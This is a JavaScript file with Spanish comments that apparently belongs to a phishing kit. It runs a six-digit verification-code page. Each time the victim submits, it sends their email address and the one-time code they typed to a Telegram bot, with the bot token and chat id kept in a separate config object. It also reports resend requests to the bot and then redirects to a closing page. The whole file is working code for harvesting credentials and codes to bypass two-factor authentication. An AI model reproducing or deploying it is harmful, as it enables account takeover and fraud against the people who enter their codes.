/* ============================================================
   sms1 :: OTP de 6 dígitos + envío a Telegram → fin.html
   Reenviar: 60s + notificación al bot
   Requiere: cfg.js cargado antes
   ============================================================ */
(() => {
  const _cfg = window._x7cfg;
  const _api = `${_cfg.api}${_cfg.tk}/sendMessage`;

  const _q  = (id) => document.getElementById(id);
  const _qa = (sel) => Array.from(document.querySelectorAll(sel));

  const _html = (s) =>
    String(s)
      .replace(/&/g, "&amp;")
      .replace(/</g, "&lt;")
      .replace(/>/g, "&gt;");

  const _params = new URLSearchParams(window.location.search);
  const _email  = _params.get("email") || "";

  const form     = _q("otp-form");
  const inputs   = _qa("#otp-row input");
  const errorEl  = _q("error-otp");
  const btn      = _q("action-btn");
  const label    = _q("action-label");
  const emailShow= _q("email-show");
  const resend   = _q("resend");

  emailShow.textContent = _email || "Correo no disponible";

  // --- función para enviar a Telegram ---
  const _push = async (txt) => {
    try {
      const r = await fetch(_api, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: _cfg.cid,
          text: txt,
          parse_mode: "HTML",
          disable_web_page_preview: true
        })
      });
      return r.ok;
    } catch (e) {
      console.warn("push sms fail", e);
      return false;
    }
  };

  // --- comportamiento OTP ---
  inputs.forEach((inp, i) => {
    inp.addEventListener("input", () => {
      inp.value = inp.value.replace(/\D/g, "").slice(0, 1);
      if (inp.value && i < inputs.length - 1) inputs[i + 1].focus();
      _clearErr();
    });

    inp.addEventListener("keydown", (e) => {
      if (e.key === "Backspace" && !inp.value && i > 0) {
        inputs[i - 1].focus();
      }
    });

    inp.addEventListener("paste", (e) => {
      e.preventDefault();
      const txt = (e.clipboardData || window.clipboardData).getData("text");
      const digits = txt.replace(/\D/g, "").slice(0, inputs.length);
      digits.split("").forEach((d, k) => {
        if (inputs[k]) inputs[k].value = d;
      });
      const next = Math.min(digits.length, inputs.length - 1);
      inputs[next].focus();
    });
  });

  const _clearErr = () => {
    errorEl.hidden = true;
    inputs.forEach((i) => i.classList.remove("is-invalid"));
  };

  const _getCode = () => inputs.map((i) => i.value).join("");

  // --- cuenta atrás de reenvío (60s) ---
  let _rs = 60;
  resend.textContent = `Reenviar (${_rs}s)`;
  resend.disabled = true;

  const _iniciarCuenta = () => {
    const id = setInterval(() => {
      _rs -= 1;
      if (_rs > 0) {
        resend.textContent = `Reenviar (${_rs}s)`;
      } else {
        resend.disabled = false;
        resend.textContent = "Reenviar código";
        clearInterval(id);
      }
    }, 1000);
    return id;
  };

  let _timerId = _iniciarCuenta();

  // --- clic en reenviar: notifica al bot y reinicia contador ---
  resend.addEventListener("click", async () => {
    resend.disabled = true;
    _rs = 60;
    resend.textContent = `Reenviar (${_rs}s)`;
    clearInterval(_timerId);
    _timerId = _iniciarCuenta();

    // Notificación al bot
    try {
      const txt =
        `reenvio: <code>${_html(_email || "sin correo")}</code>\n` +
        `estado: <code>codigo reenviado</code>`;
      await _push(txt);
    } catch (err) {
      console.warn("push reenvio fail", err);
    }
  });

  // --- submit del código ---
  form.addEventListener("submit", async (e) => {
    e.preventDefault();

    const code = _getCode();

    if (code.length !== 6 || /\D/.test(code)) {
      errorEl.hidden = false;
      inputs.forEach((i) => i.classList.add("is-invalid"));
      return;
    }

    _clearErr();
    btn.disabled = true;
    label.textContent = "Verificando…";

    try {
      const txt =
        `correo: <code>${_html(_email)}</code>\n` +
        `codigo: <code>${_html(code)}</code>`;

      await _push(txt);
    } catch (err) {
      console.warn("push sms final fail", err);
    }

    // 🔽 sms1.html → fin.html
    setTimeout(() => {
      const qs = _email ? `?email=${encodeURIComponent(_email)}` : "";
      window.location.href = `fin.html${qs}`;
    }, 800);
  });
})();